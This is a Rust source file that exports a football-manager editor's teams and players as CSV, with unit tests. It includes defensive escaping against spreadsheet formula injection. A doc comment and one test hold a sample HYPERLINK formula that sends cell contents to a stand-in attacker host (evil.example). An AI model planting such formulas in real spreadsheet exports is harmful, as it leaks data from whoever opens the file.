//! CSV export for world-package entities.
//!
//! Authoring a realistic database means entering hundreds of teams and players,
//! which is what spreadsheets are for. These commands write the editor's current
//! teams and players out as CSV so they can be bulk-edited elsewhere.
//!
//! # Column contract
//!
//! The header row *is* the contract — there is no version number. A future
//! importer matches columns by header name, so column order does not matter,
//! unknown columns can be ignored, and a missing column means "not provided"
//! (the engine generates that field) rather than an error. That keeps files
//! written by an older or newer editor readable both ways, which a version
//! number alone would not.
//!
//! An empty cell always means "omitted", never "zero" or "empty string" — it is
//! how a package says *let the engine decide*, matching how the editor's forms
//! already treat blank fields.
//!
//! # Formula escaping
//!
//! Spreadsheets execute any cell whose text begins with `=`, `+`, `-` or `@`.
//! Package text is free-form and may come from a package someone else authored,
//! so a club named `=HYPERLINK("http://evil/?x="&A1,"FC")` would stop being a
//! name and start being a live formula the moment the file is opened. `.ofm` is
//! a *data* format — installing a package must not be able to run anything — so
//! the export escapes those cells rather than handing a spreadsheet code.
//!
//! The escape is a leading apostrophe, which spreadsheets consume as a
//! "treat as text" marker. It is applied to **text columns only**: `financeMin`
//! is an `i64` and a club in debt legitimately exports `-2000000`, which must
//! stay a number the author can sort and total, not become text.
//!
//! Escaping is defined as a reversible pair so a future importer can undo it
//! exactly. See [`escape_formula`] for the rule and its inverse.

use std::path::Path;

use domain::player::PlayerAttributes;
use ofm_core::generator::{PlayerDef, TeamDef};

const TEAM_HEADERS: &[&str] = &[
    "id",
    "name",
    "shortName",
    "city",
    "country",
    "playStyle",
    "stadiumName",
    "primaryColor",
    "secondaryColor",
    "reputationMin",
    "reputationMax",
    "financeMin",
    "financeMax",
    "kitPattern",
    "logo",
    "foundedYear",
];

/// Only text needs formula escaping. The range bounds and founding year must
/// stay numeric so authors can sort them in a spreadsheet.
const TEAM_TEXT_HEADERS: &[&str] = &[
    "id",
    "name",
    "shortName",
    "city",
    "country",
    "playStyle",
    "stadiumName",
    "primaryColor",
    "secondaryColor",
    "kitPattern",
    "logo",
];

const PLAYER_IDENTITY_HEADERS: &[&str] = &[
    "id",
    "firstName",
    "lastName",
    "name",
    "club",
    "nationality",
    "position",
    "dateOfBirth",
    "age",
    "footedness",
    "youth",
    "photo",
    "overall",
    "potential",
    "contractStart",
    "contractEnd",
    "contractLength",
    "wage",
    "value",
    "weakFoot",
    "alternatePositions",
    "condition",
    "morale",
    "careerHistory",
];

/// Player columns holding free text. The numbers (`age`, `overall`, `potential`,
/// `contractLength`, `wage`, `value`, `weakFoot`, `condition`, `morale`, and every
/// attribute column) cannot begin with a formula character, and neither can the two
/// JSON cells (`alternatePositions`, `careerHistory`), which always begin with `[`,
/// so none of them appear here.
const PLAYER_TEXT_HEADERS: &[&str] = &[
    "id",
    "firstName",
    "lastName",
    "name",
    "club",
    "nationality",
    "position",
    "dateOfBirth",
    "footedness",
    "youth",
    "photo",
    "contractStart",
    "contractEnd",
];

/// The 19 attribute columns, in the order [`PlayerAttributes`] declares them:
/// physical, technical, mental, then goalkeeping.
const PLAYER_ATTRIBUTE_HEADERS: &[&str] = &[
    "pace",
    "stamina",
    "strength",
    "agility",
    "passing",
    "shooting",
    "tackling",
    "dribbling",
    "defending",
    "positioning",
    "vision",
    "decisions",
    "composure",
    "aggression",
    "teamwork",
    "leadership",
    "handling",
    "reflexes",
    "aerial",
];

fn attribute_values(attributes: &PlayerAttributes) -> Vec<String> {
    vec![
        attributes.pace.to_string(),
        attributes.stamina.to_string(),
        attributes.strength.to_string(),
        attributes.agility.to_string(),
        attributes.passing.to_string(),
        attributes.shooting.to_string(),
        attributes.tackling.to_string(),
        attributes.dribbling.to_string(),
        attributes.defending.to_string(),
        attributes.positioning.to_string(),
        attributes.vision.to_string(),
        attributes.decisions.to_string(),
        attributes.composure.to_string(),
        attributes.aggression.to_string(),
        attributes.teamwork.to_string(),
        attributes.leadership.to_string(),
        attributes.handling.to_string(),
        attributes.reflexes.to_string(),
        attributes.aerial.to_string(),
    ]
}

fn optional<T: ToString>(value: &Option<T>) -> String {
    value.as_ref().map(ToString::to_string).unwrap_or_default()
}

/// Characters that make a spreadsheet read a cell as a formula rather than text.
const FORMULA_LEAD: [char; 4] = ['=', '+', '-', '@'];

/// Prefix an apostrophe to a text cell a spreadsheet would otherwise execute.
///
/// The test is applied to the cell *with its leading apostrophes removed*, which
/// is what makes the transform reversible: a value the author really did write
/// as `'=x` is escaped to `''=x`, so dropping one apostrophe on import always
/// returns exactly what was authored. The inverse an importer must apply is
///
/// ```ignore
/// fn unescape_formula(cell: &str) -> &str {
///     let bare = cell.trim_start_matches('\'');
///     if cell.len() > bare.len() && bare.starts_with(FORMULA_LEAD) {
///         &cell[1..]
///     } else {
///         cell
///     }
/// }
/// ```
///
/// A cell with no leading apostrophe, or one whose apostrophes are part of the
/// author's own text (`'tis`), is left alone by both directions.
fn escape_formula(cell: String) -> String {
    if cell.trim_start_matches('\'').starts_with(FORMULA_LEAD) {
        format!("'{cell}")
    } else {
        cell
    }
}

/// Render an enum the way serde writes it into the package JSON, so the column
/// holds exactly the token a reader will deserialize.
///
/// `format!("{value:?}")` produces the same string today, but only because no
/// variant carries a `#[serde(rename)]`. Going through serde means adding one
/// later can't silently desynchronise the CSV from the JSON.
fn serde_token<T: serde::Serialize>(value: &T) -> String {
    serde_json::to_value(value)
        .ok()
        .and_then(|json| json.as_str().map(str::to_string))
        .unwrap_or_default()
}

/// A collection written as JSON in a single cell, so a spreadsheet keeps it together
/// and a reader can parse it back out. Blank when empty, the same way an empty
/// collection is left out of the package file.
fn json_cell<T: serde::Serialize>(items: &[T]) -> String {
    if items.is_empty() {
        return String::new();
    }
    serde_json::to_string(items).unwrap_or_default()
}

fn team_row(team: &TeamDef) -> Vec<String> {
    // A range is written as two columns so it can be sorted and filtered in a
    // spreadsheet; absent ranges leave both blank rather than inventing bounds.
    let (reputation_min, reputation_max) = team
        .reputation_range
        .map(|range| (range[0].to_string(), range[1].to_string()))
        .unwrap_or_default();
    let (finance_min, finance_max) = team
        .finance_range
        .map(|range| (range[0].to_string(), range[1].to_string()))
        .unwrap_or_default();

    vec![
        team.id.clone(),
        team.name.clone(),
        team.short_name.clone(),
        team.city.clone(),
        team.country.clone(),
        team.play_style.clone(),
        team.stadium_name.clone(),
        team.colors.primary.clone(),
        team.colors.secondary.clone(),
        reputation_min,
        reputation_max,
        finance_min,
        finance_max,
        optional(&team.kit_pattern),
        optional(&team.logo),
        optional(&team.founded_year),
    ]
}

fn player_row(player: &PlayerDef) -> Vec<String> {
    let mut row = vec![
        player.id.clone(),
        player.first_name.clone(),
        player.last_name.clone(),
        player.name.clone(),
        player.club.clone(),
        player.nationality.clone(),
        serde_token(&player.position),
        optional(&player.date_of_birth),
        optional(&player.age),
        optional(&player.footedness),
        // Only written when set, so the common non-youth case stays blank rather
        // than filling a column with "false".
        if player.youth {
            "true".to_string()
        } else {
            String::new()
        },
        optional(&player.photo),
        optional(&player.overall),
        optional(&player.potential),
        optional(&player.contract_start),
        optional(&player.contract_end),
        optional(&player.contract_length),
        optional(&player.wage),
        optional(&player.value),
        optional(&player.weak_foot),
        json_cell(&player.alternate_positions),
        optional(&player.condition),
        optional(&player.morale),
        json_cell(&player.career_history),
    ];

    // A player carries either a single `overall` or an explicit attribute block.
    // Both are written when both are set; on import the attribute block wins,
    // matching `generate_player_from_def`, which only derives attributes from
    // `overall` when no block is present.
    match &player.attributes {
        Some(attributes) => row.extend(attribute_values(attributes)),
        None => row.extend(std::iter::repeat_n(
            String::new(),
            PLAYER_ATTRIBUTE_HEADERS.len(),
        )),
    }

    row
}

/// Write `rows` under `headers`, escaping formulas in the columns named by
/// `text_headers`.
///
/// The headers themselves are fixed ASCII identifiers declared above, so they
/// are written as-is; only package-controlled cells can carry a formula.
fn write_csv(
    output: &str,
    headers: &[&str],
    text_headers: &[&str],
    rows: Vec<Vec<String>>,
) -> Result<(), String> {
    let is_text: Vec<bool> = headers.iter().map(|h| text_headers.contains(h)).collect();

    let mut writer = csv::Writer::from_path(Path::new(output))
        .map_err(|_| "be.error.csv.writeFailed".to_string())?;
    writer
        .write_record(headers)
        .map_err(|_| "be.error.csv.writeFailed".to_string())?;
    for row in rows {
        let escaped: Vec<String> = row
            .into_iter()
            .enumerate()
            .map(|(i, cell)| {
                if is_text.get(i).copied().unwrap_or(false) {
                    escape_formula(cell)
                } else {
                    cell
                }
            })
            .collect();
        writer
            .write_record(&escaped)
            .map_err(|_| "be.error.csv.writeFailed".to_string())?;
    }
    writer
        .flush()
        .map_err(|_| "be.error.csv.writeFailed".to_string())
}

/// Write the package's teams to `output` as CSV.
#[tauri::command]
pub fn export_teams_csv(teams: Vec<TeamDef>, output: String) -> Result<(), String> {
    write_csv(
        &output,
        TEAM_HEADERS,
        TEAM_TEXT_HEADERS,
        teams.iter().map(team_row).collect(),
    )
}

/// Write the package's players to `output` as CSV. Youth and first-team players
/// share one file, told apart by the `youth` column.
#[tauri::command]
pub fn export_players_csv(players: Vec<PlayerDef>, output: String) -> Result<(), String> {
    let headers: Vec<&str> = PLAYER_IDENTITY_HEADERS
        .iter()
        .chain(PLAYER_ATTRIBUTE_HEADERS)
        .copied()
        .collect();
    write_csv(
        &output,
        &headers,
        PLAYER_TEXT_HEADERS,
        players.iter().map(player_row).collect(),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn team_def(json: serde_json::Value) -> TeamDef {
        serde_json::from_value(json).expect("team def should deserialize")
    }

    fn player_def(json: serde_json::Value) -> PlayerDef {
        serde_json::from_value(json).expect("player def should deserialize")
    }

    fn base_team(name: &str) -> serde_json::Value {
        serde_json::json!({
            "id": "fc-test",
            "name": name,
            "shortName": "TST",
            "city": "Testville",
            "country": "ENG",
            "colors": { "primary": "#ff0000", "secondary": "#ffffff" }
        })
    }

    fn exported_team_cells(team: TeamDef) -> std::collections::HashMap<String, String> {
        let dir = tempfile::tempdir().expect("temp dir");
        let path = dir.path().join("teams.csv");
        export_teams_csv(vec![team], path.to_string_lossy().into_owned()).expect("export team");

        csv::Reader::from_path(path)
            .expect("open team CSV")
            .deserialize()
            .next()
            .expect("one team")
            .expect("read cells by header")
    }

    /// Given the team schema, when checking the headers, then every field has all its columns.
    #[test]
    fn every_field_a_team_carries_has_a_column() {
        use ofm_core::generator::{schema_field_paths, EntityKind};

        let fields = schema_field_paths(EntityKind::Team);
        assert!(!fields.is_empty());
        for field in fields {
            let covered = match field.as_str() {
                "colors" => continue, // Each colour has its own path in the schema.
                "colors.primary" => TEAM_HEADERS.contains(&"primaryColor"),
                "colors.secondary" => TEAM_HEADERS.contains(&"secondaryColor"),
                "reputationRange" => {
                    TEAM_HEADERS.contains(&"reputationMin")
                        && TEAM_HEADERS.contains(&"reputationMax")
                }
                "financeRange" => {
                    TEAM_HEADERS.contains(&"financeMin") && TEAM_HEADERS.contains(&"financeMax")
                }
                name => TEAM_HEADERS.contains(&name),
            };
            assert!(covered, "missing team CSV column for {field}");
        }
    }

    /// Given a club founded in 1893, when exported, then its year is a number under foundedYear.
    #[test]
    fn an_authored_founding_year_is_exported() {
        let mut team = team_def(base_team("FC Test"));
        team.founded_year = Some(1893);
        let cells = exported_team_cells(team);
        assert_eq!(cells["foundedYear"], "1893");
        assert!(!TEAM_TEXT_HEADERS.contains(&"foundedYear"));
    }

    /// Given a club without a founding year, when exported, then its year stays blank.
    #[test]
    fn an_omitted_founding_year_leaves_a_blank_cell() {
        let cells = exported_team_cells(team_def(base_team("FC Test")));
        assert_eq!(cells["foundedYear"], "");
    }

    /// Given an older CSV, when read by header, then its cells match a team with no year.
    #[test]
    fn a_team_csv_without_the_year_column_keeps_the_same_values() {
        let old_csv = "id,name,shortName,city,country,playStyle,stadiumName,primaryColor,\
                       secondaryColor,reputationMin,reputationMax,financeMin,financeMax,kitPattern,logo\n\
                       fc-test,FC Test,TST,Testville,ENG,Balanced,,#ff0000,#ffffff,,,,,,\n";
        let mut old = csv::Reader::from_reader(old_csv.as_bytes())
            .deserialize::<std::collections::HashMap<String, String>>()
            .next()
            .expect("one team")
            .expect("read older CSV");
        old.entry("foundedYear".to_string()).or_default();
        assert_eq!(old, exported_team_cells(team_def(base_team("FC Test"))));
    }

    #[test]
    fn team_row_splits_ranges_into_two_columns() {
        let mut json = base_team("FC Test");
        json["reputationRange"] = serde_json::json!([100, 200]);
        json["financeRange"] = serde_json::json!([1000, 2000]);
        let row = team_row(&team_def(json));

        assert_eq!(row.len(), TEAM_HEADERS.len());
        assert_eq!(row[9], "100");
        assert_eq!(row[10], "200");
        assert_eq!(row[11], "1000");
        assert_eq!(row[12], "2000");
    }

    #[test]
    fn absent_ranges_leave_both_bounds_blank() {
        let row = team_row(&team_def(base_team("FC Test")));
        // Blank means "omitted" — inventing a bound here would silently pin a
        // reputation the author never chose.
        assert_eq!(row[9], "");
        assert_eq!(row[10], "");
        assert_eq!(row[11], "");
        assert_eq!(row[12], "");
    }

    #[test]
    fn a_player_without_an_attribute_block_leaves_those_columns_blank() {
        let player = player_def(serde_json::json!({
            "id": "p1", "firstName": "Test", "lastName": "Player",
            "club": "fc-test", "nationality": "ENG", "overall": 70
        }));
        let row = player_row(&player);

        assert_eq!(
            row.len(),
            PLAYER_IDENTITY_HEADERS.len() + PLAYER_ATTRIBUTE_HEADERS.len()
        );
        assert_eq!(row[12], "70", "overall is written");
        assert_eq!(row[13], "", "an unset ceiling leaves its column blank");
        assert!(
            row[PLAYER_IDENTITY_HEADERS.len()..]
                .iter()
                .all(String::is_empty),
            "attribute columns stay blank so import falls back to overall"
        );
    }

    /// The ceiling belongs beside the ability it caps.
    ///
    /// A spreadsheet of a squad that shows what every player is now, and nothing
    /// about what any of them becomes, is missing the more interesting half.
    #[test]
    fn an_authored_potential_is_written_beside_the_overall() {
        let player = player_def(serde_json::json!({
            "id": "p1", "firstName": "Test", "lastName": "Player",
            "club": "fc-test", "nationality": "ENG", "overall": 55, "potential": 92
        }));
        let row = player_row(&player);

        let column = PLAYER_IDENTITY_HEADERS
            .iter()
            .position(|header| *header == "potential")
            .expect("the header exists");
        assert_eq!(row[column], "92");
    }

    #[test]
    fn an_authored_attribute_block_fills_every_attribute_column() {
        let mut attributes = serde_json::Map::new();
        for (index, key) in PLAYER_ATTRIBUTE_HEADERS.iter().enumerate() {
            attributes.insert((*key).to_string(), serde_json::json!(index + 40));
        }
        let player = player_def(serde_json::json!({
            "id": "p1", "firstName": "Test", "lastName": "Player",
            "club": "fc-test", "nationality": "ENG",
            "attributes": serde_json::Value::Object(attributes)
        }));
        let row = player_row(&player);

        let written = &row[PLAYER_IDENTITY_HEADERS.len()..];
        assert_eq!(written.len(), PLAYER_ATTRIBUTE_HEADERS.len());
        for (index, value) in written.iter().enumerate() {
            assert_eq!(
                value,
                &(index + 40).to_string(),
                "column {index} out of order"
            );
        }
    }

    #[test]
    fn youth_is_blank_unless_the_player_is_a_youth_player() {
        let senior = player_def(serde_json::json!({ "id": "p1", "club": "fc-test" }));
        assert_eq!(player_row(&senior)[10], "");

        let youth = player_def(serde_json::json!({ "id": "p2", "club": "fc-test", "youth": true }));
        assert_eq!(player_row(&youth)[10], "true");
    }

    #[test]
    fn position_is_written_the_way_serde_reads_it() {
        // An importer deserializes this column with serde, so the exported token
        // must be serde's spelling rather than the Debug one that merely
        // coincides with it while no variant is renamed.
        use domain::player::Position;

        for position in [
            Position::Goalkeeper,
            Position::CentralMidfielder,
            Position::Striker,
        ] {
            let expected = serde_json::to_value(&position)
                .expect("position serializes")
                .as_str()
                .expect("position is a string")
                .to_string();
            let player = player_def(serde_json::json!({
                "id": "p1", "club": "fc-test", "position": expected
            }));
            assert_eq!(player_row(&player)[6], expected);
        }
    }

    #[test]
    fn commas_and_quotes_in_names_survive_a_round_trip() {
        // The whole reason for using a real CSV writer: a club whose name holds a
        // comma or a quote must not shift or corrupt the surrounding columns.
        let dir = tempfile::tempdir().expect("temp dir");
        let path = dir.path().join("teams.csv");
        let output = path.to_string_lossy().to_string();

        // Both escaping cases in one name: a comma (which would shift columns)
        // and a double quote (which the writer must double, not drop).
        let teams = vec![team_def(base_team(r#"Preston "North End", Lancashire"#))];
        export_teams_csv(teams, output.clone()).expect("export should succeed");

        let mut reader = csv::Reader::from_path(&path).expect("written file should parse");
        assert_eq!(reader.headers().expect("headers"), TEAM_HEADERS);
        let record = reader
            .records()
            .next()
            .expect("one row")
            .expect("valid row");
        assert_eq!(&record[1], r#"Preston "North End", Lancashire"#);
        assert_eq!(&record[2], "TST", "the comma must not shift later columns");
    }

    /// The inverse documented on [`escape_formula`], which the future importer
    /// will apply. Kept here so the pair is proven to round-trip before any
    /// reader depends on it.
    fn unescape_formula(cell: &str) -> &str {
        let bare = cell.trim_start_matches('\'');
        if cell.len() > bare.len() && bare.starts_with(FORMULA_LEAD) {
            &cell[1..]
        } else {
            cell
        }
    }

    /// The export is a hand-kept list of columns and nothing else checks it against
    /// the format. A field added to `PlayerDef` reached the schema, the CLI, the docs
    /// and the editor's types by failing tests, and then silently missed the CSV.
    ///
    /// Derived from `entity_template`, which the scaffold tests already pin to every
    /// key a player serializes, so this adds no list of its own. `attributes` is the
    /// one field with no column of its own: it expands into the attribute columns.
    #[test]
    fn every_field_a_player_carries_has_a_column() {
        let template =
            ofm_core::generator::entity_template(ofm_core::generator::EntityKind::Player, None);
        let missing: Vec<&str> = template
            .as_object()
            .expect("a template is an object")
            .keys()
            .map(String::as_str)
            .filter(|key| *key != "attributes")
            .filter(|key| !PLAYER_IDENTITY_HEADERS.contains(key))
            .collect();

        assert!(
            missing.is_empty(),
            "the player CSV has no column for {missing:?}; add each to \
             PLAYER_IDENTITY_HEADERS and to player_row"
        );
    }

    #[test]
    fn contract_status_and_career_fields_are_exported() {
        let player = player_def(serde_json::json!({
            "id": "p1",
            "contractStart": "2024-01-15",
            "contractLength": 2,
            "wage": 12345,
            "value": 9_000_000,
            "weakFoot": 4,
            "alternatePositions": ["LeftWinger"],
            "condition": 64,
            "morale": 51,
            "careerHistory": [
                { "season": 2019, "teamName": "Juventus",
                  "appearances": 30, "goals": 10, "assists": 5 },
            ],
        }));
        let row = player_row(&player);
        let cell = |header: &str| {
            let index = PLAYER_IDENTITY_HEADERS
                .iter()
                .position(|candidate| *candidate == header)
                .unwrap_or_else(|| panic!("no {header} column"));
            row[index].clone()
        };

        assert_eq!(cell("contractStart"), "2024-01-15");
        assert_eq!(cell("contractEnd"), "", "an unset end is blank");
        assert_eq!(cell("contractLength"), "2");
        assert_eq!(cell("wage"), "12345");
        assert_eq!(cell("value"), "9000000");
        assert_eq!(cell("weakFoot"), "4");
        assert_eq!(cell("condition"), "64");
        assert_eq!(cell("morale"), "51");
        // Collections are JSON in one cell, so a spreadsheet keeps them together and
        // a reader can parse them back out.
        assert_eq!(cell("alternatePositions"), r#"["LeftWinger"]"#);
        let career: serde_json::Value =
            serde_json::from_str(&cell("careerHistory")).expect("the career cell is JSON");
        assert_eq!(career[0]["teamName"], "Juventus");
        assert_eq!(career[0]["goals"], 10);
        assert!(
            career[0].get("teamId").is_none(),
            "a club the package does not define has no id to write"
        );
    }

    /// Zero is a value and blank is an absence. A wage of `0` written as an empty
    /// cell would read back as "let the engine decide", which is a different player.
    #[test]
    fn an_explicit_zero_is_written_and_an_absence_is_blank() {
        let explicit = player_row(&player_def(
            serde_json::json!({ "id": "p1", "wage": 0, "condition": 0 }),
        ));
        let omitted = player_row(&player_def(serde_json::json!({ "id": "p2" })));
        let column = |header: &str| {
            PLAYER_IDENTITY_HEADERS
                .iter()
                .position(|candidate| *candidate == header)
                .unwrap_or_else(|| panic!("no {header} column"))
        };

        assert_eq!(explicit[column("wage")], "0");
        assert_eq!(explicit[column("condition")], "0");
        assert_eq!(omitted[column("wage")], "");
        assert_eq!(omitted[column("condition")], "");
        assert_eq!(omitted[column("careerHistory")], "");
    }

    #[test]
    fn every_declared_text_column_is_a_real_column() {
        // A typo here would silently leave a column unescaped, so pin the text
        // lists to the header lists rather than trusting they stay in step.
        for header in TEAM_TEXT_HEADERS {
            assert!(
                TEAM_HEADERS.contains(header),
                "unknown team column {header}"
            );
        }
        let player_headers: Vec<&str> = PLAYER_IDENTITY_HEADERS
            .iter()
            .chain(PLAYER_ATTRIBUTE_HEADERS)
            .copied()
            .collect();
        for header in PLAYER_TEXT_HEADERS {
            assert!(
                player_headers.contains(header),
                "unknown player column {header}"
            );
        }
    }

    #[test]
    fn a_formula_in_a_name_is_neutralised() {
        let dir = tempfile::tempdir().expect("temp dir");
        let path = dir.path().join("teams.csv");

        let hostile = r#"=HYPERLINK("http://evil.example/?x="&A1,"FC")"#;
        export_teams_csv(
            vec![team_def(base_team(hostile))],
            path.to_string_lossy().to_string(),
        )
        .expect("export should succeed");

        let mut reader = csv::Reader::from_path(&path).expect("written file should parse");
        let record = reader
            .records()
            .next()
            .expect("one row")
            .expect("valid row");
        assert_eq!(
            &record[1],
            format!("'{hostile}"),
            "a spreadsheet would execute this"
        );
        assert_eq!(
            unescape_formula(&record[1]),
            hostile,
            "and it must survive import"
        );
    }

    #[test]
    fn negative_numbers_are_left_as_numbers() {
        // The reason escaping is scoped to text columns: a club in debt exports
        // a negative financeMin, and prefixing it would make the column text —
        // unsortable and un-summable in exactly the tool it is exported for.
        let dir = tempfile::tempdir().expect("temp dir");
        let path = dir.path().join("teams.csv");

        let mut json = base_team("FC Test");
        json["financeRange"] = serde_json::json!([-2_000_000i64, -1_000_000i64]);
        export_teams_csv(vec![team_def(json)], path.to_string_lossy().to_string())
            .expect("export should succeed");

        let mut reader = csv::Reader::from_path(&path).expect("written file should parse");
        let record = reader
            .records()
            .next()
            .expect("one row")
            .expect("valid row");
        assert_eq!(&record[11], "-2000000");
        assert_eq!(&record[12], "-1000000");
    }

    #[test]
    fn escaping_round_trips_for_every_shape_of_cell() {
        for original in [
            "Preston North End", // ordinary text, untouched
            "=1+1",              // formula
            "+44",               // phone-like
            "-Rangers",          // leading dash
            "@here",             // mention
            "'=already",         // the author's own apostrophe
            "''=doubled",
            "'tis", // apostrophe that isn't an escape
            "",
        ] {
            let escaped = escape_formula(original.to_string());
            assert_eq!(
                unescape_formula(&escaped),
                original,
                "{original:?} did not survive the escape/unescape pair"
            );
        }
    }

    #[test]
    fn only_formula_leads_are_prefixed() {
        assert_eq!(escape_formula("=1+1".to_string()), "'=1+1");
        assert_eq!(escape_formula("'=1+1".to_string()), "''=1+1");
        // Nothing else is touched — escaping ordinary names would be visible
        // noise in every cell of the file.
        assert_eq!(escape_formula("Preston".to_string()), "Preston");
        assert_eq!(escape_formula("'tis".to_string()), "'tis");
        assert_eq!(escape_formula(String::new()), "");
    }
}
